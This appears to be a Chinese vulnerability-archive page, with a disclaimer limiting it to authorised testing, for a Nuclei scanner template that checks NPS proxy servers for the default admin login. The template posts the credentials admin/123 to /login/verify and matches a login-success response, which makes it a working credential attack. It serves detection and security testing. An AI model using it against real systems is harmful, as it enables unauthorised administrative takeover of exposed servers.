---
title: 'nps-default-login: NPS Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: NPS Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nps/nps-default-login.yaml
biupoc_url: https://poc.biu.life/ti/3tf8jd_X1NTZWjyTBw71yBXsFtcZRkA1VTLKSzt_9aeXAjidyH7Oz7ZmVXfELZvhME2t8mg
references:
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/ehang-io/nps
- https://docs.markhh.com/pages/networks/nps/
---

# nps-default-login: NPS Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3tf8jd_X1NTZWjyTBw71yBXsFtcZRkA1VTLKSzt_9aeXAjidyH7Oz7ZmVXfELZvhME2t8mg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NPS Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

NPS default admin credentials were discovered.

## PoC

```yaml
id: nps-default-login

info:
  name: NPS Default Login
  author: pikpikcu
  severity: high
  description: NPS default admin credentials were discovered.
  reference:
    - https://docs.microfocus.com/NNMi/10.30/Content/Administer/Hardening/confCC2b_pwd.htm
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: nps,default-login,vuln

http:
  - raw:
      - |
        POST /login/verify HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{Hostname}}/login/index

        username={{username}}&password={{password}}

    payloads:
      username:
        - admin
      password:
        - 123
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "application/json"
        part: header
        condition: and

      - type: word
        words:
          - '"msg": "login success"'
          - '"status": 1'
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210090b24882224d2a6956d8f09ac3812dd25dfe64c57983985a8805cf6756c53260022100c09aa061ab036987ab4b568257ca38453c4472aeab2d665a81aed3d61b4016df:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nps-default-login-nps-default-login.yaml`](../../pocs/2025/2025_nps-default-login-nps-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nps/nps-default-login.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/ehang-io/nps
- https://docs.markhh.com/pages/networks/nps/
